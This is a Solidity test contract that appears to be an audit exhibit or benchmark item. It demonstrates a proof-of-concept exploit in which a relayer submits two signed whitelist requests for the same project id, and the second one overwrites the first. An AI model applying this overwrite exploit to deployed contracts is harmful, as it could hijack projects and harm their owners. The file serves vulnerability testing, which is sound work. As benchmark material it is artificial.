// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        nft.mint(signer, 1);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);

        bytes32 pid = keccak256("project-overwrite");
        string memory base64Proposal = "proposal";
        string memory url1 = "https://server1";
        string memory url2 = "https://server2";

        (bytes memory sig1, ) = generateSignature(pid, base64Proposal, url1);
        (bytes memory sig2, ) = generateSignature(pid, base64Proposal, url2);

        address relayer = address(0xBEEF);
        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsersWithSig(
            pid, base64Proposal, address(0), url1, 1, sig1
        );

        bytes4 sel = bytes4(
            keccak256("createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)")
        );
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(sel, pid, base64Proposal, address(0), url2, 1, sig2)
        );
        vm.stopPrank();

        assertTrue(req1 != bytes32(0), "first request created");
        assertTrue(ok, "second whitelist request should succeed and overwrite (vulnerability)");
    }
}
